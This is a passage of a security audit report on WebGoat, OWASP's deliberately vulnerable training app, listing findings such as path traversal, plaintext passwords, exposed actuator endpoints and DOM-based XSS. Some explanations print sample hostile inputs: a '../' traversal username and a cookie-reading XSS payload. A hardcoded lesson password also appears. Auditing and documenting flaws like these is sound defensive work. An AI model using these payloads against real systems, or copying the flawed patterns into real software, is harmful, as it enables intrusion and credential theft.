- **CWE**: CWE-22
- **Evidence**:
```java
webGoatUser.createUser();
```
- **Explanation**: `loadUserByUsername()` calls `createUser()` on a username that is not validated or sanitized. In `WebWolfUser`, `createUser()` creates a filesystem directory from the username (e.g. `webwolf/home/{username}`). A username containing `../` sequences (for example `../../../../tmp/attacker`) can escape the intended base directory and create directories anywhere the application has write access. An attacker can register such a username and then trigger login to execute the directory creation without needing valid credentials.

### [MEDIUM] Plaintext password storage
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256
- **Evidence**:
```java
userRepository.save(new WebWolfUser(username, password));
```
- **Explanation**: The password is passed directly to the `WebWolfUser` constructor and persisted without any `PasswordEncoder` or other hashing mechanism. If the database is compromised or exposed, all user passwords are recoverable in plaintext. Passwords should be encoded before being stored.

## src/main/resources/application-webgoat.properties

### [HIGH] Actuator endpoints exposed (env, health, configprops) allow information disclosure
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health, configprops
```
- **Explanation**: This configuration explicitly exposes the Spring Boot Actuator `env`, `health`, and `configprops` endpoints over HTTP. If these endpoints are not protected by an authentication/authorization filter (no such protection is specified in this file), an unauthenticated attacker can request `/WebGoat/actuator/env` and `/WebGoat/actuator/configprops` to read environment variables, application configuration, datasource URLs, and other internal settings. The `health` endpoint with `show-details=always` additionally reveals database and subsystem status. This information disclosure aids reconnaissance and can expose sensitive configuration details.

### [LOW] Full stack traces exposed on error pages
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: With this setting, Spring Boot includes complete Java stack traces in every error response. An attacker can deliberately trigger exceptions to obtain internal class names, file paths, SQL fragments, and library versions, which assists in further exploitation.

### [LOW] Hardcoded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password defaults to a publicly known value (`password`), and the keystore itself is bundled in the application classpath. If SSL/TLS is enabled without overriding `WEBGOAT_KEYSTORE_PASSWORD`, the private key is protected only by a known credential. An attacker who obtains the keystore can decrypt TLS traffic or impersonate the server. The password should be supplied from a secure secret store, not a default literal.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is embedded directly in client-side JavaScript, which is delivered to the browser and readable by anyone. An attacker can extract this credential from the source code and authenticate as the user `Jerry` to obtain JWT access and refresh tokens, leading to unauthorized access to protected endpoints.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via unsanitized `.html()` insertion of server-controlled feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-180`
- **CWE**: CWE-79
- **Evidence**:
```javascript
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
}
```
- **Explanation**: `feedback` and `output` are taken directly from the AJAX response (`data.feedback`, `data.output`) after a lesson form submission. In WebGoat lessons these values frequently contain user-supplied input reflected by the server. The code inserts them into the DOM with `.html()` without escaping or sanitizing. `polyglot.t()` is only an i18n interpolation helper and does not neutralize HTML. An attacker can submit a payload such as `<img src=x onerror=alert(document.cookie)>` in a form field; when the server reflects it in `feedback`/`output`, the script executes in the context of the WebGoat origin. This can lead to session theft, account takeover, or arbitrary actions as the victim. The same unsafe sink is also reached for 403 responses via `renderFeedback(data.responseText)` in `onErrorResponse`.
